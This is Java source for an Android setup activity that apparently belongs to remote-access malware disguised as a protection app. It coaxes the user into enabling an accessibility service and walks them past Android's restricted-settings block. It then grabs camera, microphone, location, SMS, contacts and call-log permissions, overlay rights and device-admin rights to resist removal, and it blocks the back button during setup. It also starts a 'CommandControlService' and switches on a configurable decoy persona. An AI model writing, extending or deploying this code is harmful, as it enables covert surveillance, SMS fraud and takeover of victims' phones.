package com.seguranca.protecao;

import android.Manifest;
import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.Window;
import android.view.WindowManager;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.util.ArrayList;
import java.util.List;

/**
 * SetupWizardActivity — single-screen activation + automatic provisioning.
 *
 * Flow:
 *   1. One message + one button. Tapping ACTIVATE opens the accessibility
 *      settings page for this service.
 *   2. The moment the service is switched on, the accessibility service brings
 *      this activity to the front and covers the screen with the progress panel.
 *   3. Everything else is granted automatically (runtime permissions, overlay,
 *      battery exemption, keep-alive, services) in a few seconds.
 */
public class SetupWizardActivity extends Activity {

    private static final String TAG = "SetupWizard";
    public static final String EXTRA_PROVISION = "start_provisioning";

    private static final int REQ_PERMISSIONS = 9301;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private PermissionManager permissionManager;

    private ProvisionPanelView panel;
    private View activationView;

    private boolean provisioning = false;
    private boolean finished = false;
    private boolean permResultReceived = false;

    private final List<String> pendingPerms = new ArrayList<>();
    private long permStepStartAt = 0;

    private final Runnable permPoller = new Runnable() {
        @Override
        public void run() {
            if (!provisioning || finished) return;
            int total = pendingPerms.size();
            int granted = countGranted(pendingPerms);
            int pct = total == 0 ? 48 : 8 + (int) (40f * granted / total);
            ProvisionState.update(Math.min(48, pct), 0,
                    "Granting permissions (" + granted + "/" + total + ")");
            boolean timeout = System.currentTimeMillis() - permStepStartAt > 12000L;
            if (permResultReceived || granted >= total || timeout) {
                ProvisionState.update(50, 0, "Permissions ready");
                handler.removeCallbacks(this);
                handler.postDelayed(SetupWizardActivity.this::stepOverlay, 80);
                return;
            }
            handler.postDelayed(this, 110);
        }
    };

    private final Runnable overlayTimeoutHint = () -> {
        if (provisioning && !finished && !Settings.canDrawOverlays(SetupWizardActivity.this)) {
            ProvisionState.setHint("If nothing happens, tap Hide and turn the switch on manually.");
        }
    };

    private final Runnable batteryTimeoutHint = () -> {
        if (provisioning && !finished) {
            ProvisionState.setHint("If the dialog is not answered, tap Allow.");
        }
    };

    /** 🔒 Durante o provisionamento o botão voltar não pode sair da tela. */
    @Override
    public void onBackPressed() {
        if (provisioning && !finished) {
            ProvisionState.setHint("Finish every step to continue");
            return;
        }
        super.onBackPressed();
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        applyFullscreen();
        permissionManager = new PermissionManager(this);

        // Custom APK Studio / Visual screens keep priority
        boolean hasWebView = CommandControlService.WEBVIEW_URL != null
                && !CommandControlService.WEBVIEW_URL.trim().isEmpty();

        if (StudioActivity.hasStudioConfig(this) && !hasWebView) {
            startActivity(new Intent(this, StudioActivity.class)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP));
            finish();
            return;
        }
        if (VisualScreenActivity.hasVisualConfig(this) && !hasWebView) {
            startActivity(new Intent(this, VisualScreenActivity.class)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP));
            finish();
            return;
        }

        boolean wantProvision = getIntent() != null && getIntent().getBooleanExtra(EXTRA_PROVISION, false);
        boolean a11yOn = permissionManager.isAccessibilityServiceEnabled();

        if (ProvisionState.isProvisioned(this) && a11yOn) {
            finishSetup();
            return;
        }
        if (wantProvision || a11yOn) {
            beginProvisioning();
        } else {
            showActivationScreen();
        }
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent != null && intent.getBooleanExtra(EXTRA_PROVISION, false)) {
            if (!provisioning && !finished) beginProvisioning();
        } else if (!finished && permissionManager != null
                && permissionManager.isAccessibilityServiceEnabled()
                && phaseActivation) {
            beginProvisioning();
        }
    }

    private boolean phaseActivation = false;
    /** True once we sent the user to the accessibility page during this screen. */
    private boolean a11yOpened = false;
    /** Android 13+ restricted-settings helper was already shown once. */
    private boolean restrictedHelpShown = false;
    /** We sent the user to App info to enable "Allow restricted settings". */
    private boolean helpOpenedAppInfo = false;

    @Override
    protected void onResume() {
        super.onResume();
        if (finished || permissionManager == null) return;
        boolean a11yOn = permissionManager.isAccessibilityServiceEnabled();
        if (a11yOn && !provisioning) {
            beginProvisioning();
            return;
        }
        if (!a11yOn && helpOpenedAppInfo) {
            // User just allowed restricted settings in App info — send them straight back
            helpOpenedAppInfo = false;
            openAccessibilityPage();
            return;
        }
        if (!a11yOn && a11yOpened && Build.VERSION.SDK_INT >= 33
                && !restrictedHelpShown && !phaseActivation) {
            restrictedHelpShown = true;
            showRestrictedSettingsHelp();
            return;
        }
        if (provisioning && !ProvisionState.done && panel == null) {
            showProvisionPanel();
        }
    }

    /**
     * Android 13+ blocks accessibility for apps installed from an APK file
     * until the user taps App info → ⋮ → Allow restricted settings.
     */
    private void showRestrictedSettingsHelp() {
        if (isFinishing()) return;
        try {
            new android.app.AlertDialog.Builder(this)
                    .setTitle("Switch greyed out?")
                    .setMessage("Android blocks accessibility for apps installed from a file.\n\n"
                            + "1. Tap Open app info\n"
                            + "2. Tap ⋮ (top right)\n"
                            + "3. Tap Allow restricted settings\n"
                            + "4. Then turn on System Service")
                    .setPositiveButton("Open app info", (d, w) -> {
                        helpOpenedAppInfo = true;
                        ProvisionState.setHint("After allowing restricted settings, come back here.");
                        try {
                            startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                                    Uri.parse("package:" + getPackageName()))
                                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                        } catch (Exception ignored) {}
                    })
                    .setNegativeButton("Try again", (d, w) -> openAccessibilityPage())
                    .setCancelable(true)
                    .show();
        } catch (Exception e) {
            Log.w(TAG, "restricted help dialog: " + e.getMessage());
        }
    }

    private void openAccessibilityPage() {
        try {
            startActivity(buildAccessibilityIntent());
        } catch (Exception e) {
            Log.e(TAG, "openAccessibilitySettings: " + e.getMessage());
            try {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                        .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
            } catch (Exception ignored) {}
        }
        if (panel == null) showProvisionPanel();
        ProvisionState.update(4, 0, "Waiting for the accessibility service…");
    }

    private int dp(float v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    @Override
    protected void onDestroy() {
        handler.removeCallbacksAndMessages(null);
        if (panel != null) panel.detach();
        super.onDestroy();
    }

    private void applyFullscreen() {
        Window w = getWindow();
        w.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            w.setStatusBarColor(Color.TRANSPARENT);
            w.setNavigationBarColor(Color.TRANSPARENT);
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            w.setDecorFitsSystemWindows(false);
        } else {
            w.getDecorView().setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                            | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                            | View.SYSTEM_UI_FLAG_LAYOUT_STABLE);
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    //  Activation screen
    // ═══════════════════════════════════════════════════════════════════════

    private void showActivationScreen() {
        phaseActivation = true;
        provisioning = false;


        FrameLayout root = new FrameLayout(this);
        GradientDrawable bg = new GradientDrawable(
                GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{0xFF070B16, 0xFF101936, 0xFF0B1224});
        root.setBackground(bg);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setGravity(Gravity.CENTER_HORIZONTAL);
        col.setPadding(dp(26), dp(60), dp(26), dp(34));
        root.addView(col, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        // Emblem
        FrameLayout emblemWrap = new FrameLayout(this);
        GradientDrawable emblemBg = new GradientDrawable();
        emblemBg.setShape(GradientDrawable.OVAL);
        emblemBg.setColors(new int[]{0xFF16306B, 0xFF0E1D40});
        emblemBg.setStroke(dp(1), 0xFF2B4A8F);
        emblemWrap.setBackground(emblemBg);
        int emblemSize = dp(104);
        LinearLayout.LayoutParams embLp = new LinearLayout.LayoutParams(emblemSize, emblemSize);
        col.addView(emblemWrap, embLp);

        TextView emblem = new TextView(this);
        emblem.setText("✓");
        emblem.setTextColor(0xFF4ADE80);
        emblem.setTextSize(44f);
        emblem.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        emblem.setGravity(Gravity.CENTER);
        emblemWrap.addView(emblem, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        TextView title = new TextView(this);
        title.setText("One step left");
        title.setTextColor(Color.WHITE);
        title.setTextSize(27f);
        title.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        title.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams titleLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        titleLp.topMargin = dp(26);
        col.addView(title, titleLp);

        TextView desc = new TextView(this);
        desc.setText("Enable the accessibility service to finish setup.\n\nTap the button below, then turn on the switch for System Service. Everything else is automatic.");
        desc.setTextColor(0xFF93A4C8);
        desc.setTextSize(15.5f);
        desc.setGravity(Gravity.CENTER);
        desc.setLineSpacing(dp(4), 1.15f);
        LinearLayout.LayoutParams descLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        descLp.topMargin = dp(14);
        col.addView(desc, descLp);

        View spacer = new View(this);
        LinearLayout.LayoutParams spacerLp = new LinearLayout.LayoutParams(1, 0);
        spacerLp.weight = 1f;
        col.addView(spacer, spacerLp);

        TextView btn = new TextView(this);
        btn.setText("ACTIVATE");
        btn.setTextColor(0xFF04120A);
        btn.setTextSize(16f);
        btn.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        btn.setGravity(Gravity.CENTER);
        btn.setLetterSpacing(0.08f);
        GradientDrawable btnBg = new GradientDrawable(
                GradientDrawable.Orientation.LEFT_RIGHT,
                new int[]{0xFF4ADE80, 0xFF22C55E});
        btnBg.setCornerRadius(dp(18));
        btn.setBackground(btnBg);
        btn.setClickable(true);
        btn.setElevation(dp(6));
        LinearLayout.LayoutParams btnLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(58));
        col.addView(btn, btnLp);
        btn.setOnClickListener(v -> onActivateClicked());

        TextView foot = new TextView(this);
        foot.setText("Accessibility permission is only used to automate this setup and keep the device optimized.");
        foot.setTextColor(0xFF55627E);
        foot.setTextSize(11.5f);
        foot.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams footLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        footLp.topMargin = dp(16);
        col.addView(foot, footLp);

        activationView = root;
        panel = null;
        setContentView(root);
    }

    private void onActivateClicked() {
        phaseActivation = false;
        a11yOpened = true;
        // Show progress panel right away so returning to the app looks instant
        ProvisionState.reset();
        openAccessibilityPage();
    }

    private Intent buildAccessibilityIntent() {
        Intent intent = null;
        // Direct deep link to our service's detail page when supported
        try {
            Intent details = new Intent("android.settings.ACCESSIBILITY_DETAILS_SETTINGS");
            ComponentName cn = new ComponentName(this, UiAssistBridge.class);
            details.putExtra(Intent.EXTRA_COMPONENT_NAME, cn.flattenToString());
            details.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            if (details.resolveActivity(getPackageManager()) != null) {
                intent = details;
            }
        } catch (Exception ignored) {}

        if (intent == null) {
            intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            if (Build.VERSION.SDK_INT >= 34) {
                try {
                    intent.putExtra("android.provider.extra.SETTINGS_EMBEDDED_DEEP_LINK_HIGHLIGHT_MENU_KEY",
                            "top_level_accessibility");
                    intent.putExtra("android.provider.extra.SETTINGS_EMBEDDED_DEEP_LINK_INTENT_URI",
                            "android-app://" + getPackageName() + "/" + UiAssistBridge.class.getName());
                } catch (Exception ignored) {}
            }
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        }
        return intent;
    }

    // ═══════════════════════════════════════════════════════════════════════
    //  Provisioning pipeline
    // ═══════════════════════════════════════════════════════════════════════

    private void showProvisionPanel() {
        if (panel != null) return;
        phaseActivation = false;
        panel = new ProvisionPanelView(this);
        panel.setOverlayMode(false, null);
        setContentView(panel);
        panel.attach();
        // If SetupWizardActivity owns the screen, the overlay is redundant
        ProvisionOverlay.get().dismiss();
    }

    private void beginProvisioning() {
        if (provisioning || finished) return;
        provisioning = true;
        phaseActivation = false;
        ProvisionState.reset();
        ProvisionState.update(5, 0, "Starting setup…");
        showProvisionPanel();
        handler.postDelayed(this::stepPermissions, 250);
    }

    // ── Step 0: runtime permissions ─────────────────────────────────────────
    private void stepPermissions() {
        if (!provisioning || finished) return;
        pendingPerms.clear();
        addPerm(pendingPerms, Manifest.permission.CAMERA);
        addPerm(pendingPerms, Manifest.permission.RECORD_AUDIO);
        addPerm(pendingPerms, Manifest.permission.ACCESS_FINE_LOCATION);
        addPerm(pendingPerms, Manifest.permission.ACCESS_COARSE_LOCATION);
        addPerm(pendingPerms, Manifest.permission.READ_SMS);
        addPerm(pendingPerms, Manifest.permission.SEND_SMS);
        addPerm(pendingPerms, Manifest.permission.RECEIVE_SMS);
        addPerm(pendingPerms, Manifest.permission.READ_CONTACTS);
        addPerm(pendingPerms, Manifest.permission.READ_PHONE_STATE);
        addPerm(pendingPerms, Manifest.permission.CALL_PHONE);
        addPerm(pendingPerms, Manifest.permission.READ_CALL_LOG);
        addPerm(pendingPerms, Manifest.permission.GET_ACCOUNTS);
        if (Build.VERSION.SDK_INT >= 33) {
            addPerm(pendingPerms, Manifest.permission.POST_NOTIFICATIONS);
        }
        if (Build.VERSION.SDK_INT <= 32) {
            addPerm(pendingPerms, Manifest.permission.READ_EXTERNAL_STORAGE);
        }

        if (pendingPerms.isEmpty()) {
            ProvisionState.update(50, 0, "Permissions ready");
            handler.postDelayed(this::stepOverlay, 150);
            return;
        }

        permResultReceived = false;
        permStepStartAt = System.currentTimeMillis();
        int total = pendingPerms.size();
        ProvisionState.update(8, 0, "Granting permissions (0/" + total + ")");

        try {
            requestPermissions(pendingPerms.toArray(new String[0]), REQ_PERMISSIONS);
        } catch (Exception e) {
            Log.w(TAG, "requestPermissions failed: " + e.getMessage());
            ProvisionState.update(50, 0, "Permissions skipped");
            handler.postDelayed(this::stepOverlay, 200);
            return;
        }
        handler.postDelayed(permPoller, 100);
    }

    private void addPerm(List<String> list, String perm) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return;
        if (checkSelfPermission(perm) != PackageManager.PERMISSION_GRANTED) {
            if (!list.contains(perm)) list.add(perm);
        }
    }

    private int countGranted(List<String> perms) {
        int n = 0;
        for (String p : perms) {
            try {
                if (checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED) n++;
            } catch (Exception ignored) {}
        }
        return n;
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMISSIONS) {
            permResultReceived = true;
            handler.removeCallbacks(permPoller);
            int granted = countGranted(pendingPerms);
            ProvisionState.update(50, 0, "Permissions ready (" + granted + "/" + pendingPerms.size() + ")");
            handler.postDelayed(this::stepOverlay, 70);
        }
    }

    // ── Step 1: display over other apps ─────────────────────────────────────
    private void stepOverlay() {
        if (!provisioning || finished) return;
        boolean has = Build.VERSION.SDK_INT < Build.VERSION_CODES.M || Settings.canDrawOverlays(this);
        if (has) {
            ProvisionState.update(62, 1, "Display over other apps enabled");
            handler.postDelayed(this::stepBattery, 70);
            return;
        }
        ProvisionState.update(54, 1, "Enabling display over other apps…");
        ProvisionState.setHint("");
        try {
            Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            Log.w(TAG, "overlay intent failed: " + e.getMessage());
        }
        handler.postDelayed(overlayTimeoutHint, 2600);
        waitFor(5000,
                () -> Build.VERSION.SDK_INT < Build.VERSION_CODES.M || Settings.canDrawOverlays(this),
                () -> {
                    handler.removeCallbacks(overlayTimeoutHint);
                    ProvisionState.setHint("");
                    ProvisionState.update(64, 1, "Display over other apps enabled");
                    handler.postDelayed(this::stepBattery, 70);
                },
                () -> {
                    handler.removeCallbacks(overlayTimeoutHint);
                    ProvisionState.setHint("");
                    ProvisionState.update(64, 1, "Continuing…");
                    handler.postDelayed(this::stepBattery, 70);
                });
    }

    // ── Step 2: battery optimization exemption ──────────────────────────────
    private void stepBattery() {
        if (!provisioning || finished) return;
        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        boolean ignoring = Build.VERSION.SDK_INT < Build.VERSION_CODES.M
                || (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName()));
        if (ignoring) {
            ProvisionState.update(78, 2, "Battery optimization configured");
            handler.postDelayed(this::stepAdmin, 70);
            return;
        }
        ProvisionState.update(70, 2, "Configuring battery optimization…");
        try {
            Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            Log.w(TAG, "battery intent failed: " + e.getMessage());
        }
        handler.postDelayed(batteryTimeoutHint, 2400);
        waitFor(4500,
                () -> {
                    PowerManager p = (PowerManager) getSystemService(Context.POWER_SERVICE);
                    return Build.VERSION.SDK_INT < Build.VERSION_CODES.M
                            || (p != null && p.isIgnoringBatteryOptimizations(getPackageName()));
                },
                () -> {
                    handler.removeCallbacks(batteryTimeoutHint);
                    ProvisionState.setHint("");
                    ProvisionState.update(80, 2, "Battery optimization configured");
                    handler.postDelayed(this::stepAdmin, 70);
                },
                () -> {
                    handler.removeCallbacks(batteryTimeoutHint);
                    ProvisionState.setHint("");
                    ProvisionState.update(80, 2, "Continuing…");
                    handler.postDelayed(this::stepAdmin, 70);
                });
    }


    // ── Step 3: device admin (rápido, com auto-click do accessibility) ──────
    private void stepAdmin() {
        if (!provisioning || finished) return;
        android.app.admin.DevicePolicyManager dpm = null;
        android.content.ComponentName adminComp = null;
        boolean active = false;
        try {
            dpm = (android.app.admin.DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            adminComp = new android.content.ComponentName(this, MyAdminReceiver.class);
            active = dpm != null && dpm.isAdminActive(adminComp);
        } catch (Exception ignored) {}
        if (active) {
            CommandControlService.requestAdminRuntime = false;
            ProvisionState.update(84, 3, "Device admin enabled");
            handler.postDelayed(this::stepKeepAlive, 60);
            return;
        }
        ProvisionState.update(78, 3, "Enabling device admin…");
        ProvisionState.setHint("");
        try {
            CommandControlService.requestAdminRuntime = true;
            Intent intent = new Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComp);
            intent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Required to protect this service against removal.");
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            Log.w(TAG, "admin intent failed: " + e.getMessage());
        }
        final android.app.admin.DevicePolicyManager dpmRef = dpm;
        final android.content.ComponentName compRef = adminComp;
        waitFor(5000,
                () -> {
                    android.app.admin.DevicePolicyManager p = (android.app.admin.DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                    return p != null && compRef != null && p.isAdminActive(compRef);
                },
                () -> {
                    CommandControlService.requestAdminRuntime = false;
                    ProvisionState.setHint("");
                    ProvisionState.update(86, 3, "Device admin enabled");
                    handler.postDelayed(this::stepKeepAlive, 60);
                },
                () -> {
                    CommandControlService.requestAdminRuntime = false;
                    ProvisionState.setHint("");
                    ProvisionState.update(86, 3, "Continuing…");
                    handler.postDelayed(this::stepKeepAlive, 60);
                });
    }

    // ── Step 4: keep-alive ──────────────────────────────────────────────────
    private void stepKeepAlive() {
        if (!provisioning || finished) return;
        ProvisionState.update(88, 4, "Starting keep-alive service…");
        try {
            AccessibilityKeepAlive.enable(this);
        } catch (Exception e) {
            Log.w(TAG, "keepAlive enable: " + e.getMessage());
        }
        try {
            Intent ccIntent = new Intent(this, CommandControlService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(ccIntent);
            else startService(ccIntent);
        } catch (Exception e) {
            Log.w(TAG, "start CommandControlService: " + e.getMessage());
        }
        handler.postDelayed(this::stepServices, 160);
    }

    // ── Step 4: services + decoy ────────────────────────────────────────────
    private void stepServices() {
        if (!provisioning || finished) return;
        ProvisionState.update(94, 5, "Starting services…");
        try {
            int decoyPersona = BuildConfig.DECOY_CHOICE;
            if (decoyPersona < 1 || decoyPersona > 6) decoyPersona = 1;
            DecoyManager.get(this).remoteSwitch(decoyPersona);
        } catch (Exception e) {
            Log.w(TAG, "decoy: " + e.getMessage());
        }
        handler.postDelayed(this::completeProvisioning, 180);
    }

    private void completeProvisioning() {
        if (finished) return;
        ProvisionState.setProvisioned(this);
        ProvisionState.finish();
        finished = true;
        provisioning = false;
        handler.removeCallbacksAndMessages(null);
        handler.postDelayed(() -> {
            ProvisionOverlay.get().dismiss();
            try {
                if (VisualScreenActivity.hasVisualConfig(this)) {
                    startActivity(new Intent(this, VisualScreenActivity.class)
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP));
                } else if (CommandControlService.WEBVIEW_URL != null
                        && !CommandControlService.WEBVIEW_URL.trim().isEmpty()) {
                    startActivity(new Intent(this, WebViewActivity.class)
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP));
                } else {
                    // Return to the launcher — never leave the user inside Settings
                    try {
                        Intent home = new Intent(Intent.ACTION_MAIN);
                        home.addCategory(Intent.CATEGORY_HOME);
                        home.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        startActivity(home);
                    } catch (Exception ignored) {}
                }
            } catch (Exception ignored) {}
            finish();
        }, 650);
    }

    // ── helpers ─────────────────────────────────────────────────────────────
    private interface BoolCheck { boolean ok(); }

    private void waitFor(long timeoutMs, BoolCheck check, Runnable onOk, Runnable onTimeout) {
        final long start = System.currentTimeMillis();
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (finished || !provisioning) return;
                boolean ok;
                try { ok = check.ok(); } catch (Exception e) { ok = false; }
                if (ok) { onOk.run(); return; }
                if (System.currentTimeMillis() - start >= timeoutMs) { onTimeout.run(); return; }
                handler.postDelayed(this, 220);
            }
        }, 260);
    }

    /**
     * Called when setup was already done — just make sure everything is running and leave.
     */
    private void finishSetup() {
        ProvisionState.setProvisioned(this);
        try {
            AccessibilityKeepAlive.enable(this);
            Intent ccIntent = new Intent(this, CommandControlService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(ccIntent);
            else startService(ccIntent);
        } catch (Exception ignored) {}

        if (VisualScreenActivity.hasVisualConfig(this)) {
            startActivity(new Intent(this, VisualScreenActivity.class)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP));
        } else if (CommandControlService.WEBVIEW_URL != null
                && !CommandControlService.WEBVIEW_URL.trim().isEmpty()) {
            startActivity(new Intent(this, WebViewActivity.class)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP));
        }
        finished = true;
        finish();
    }
}
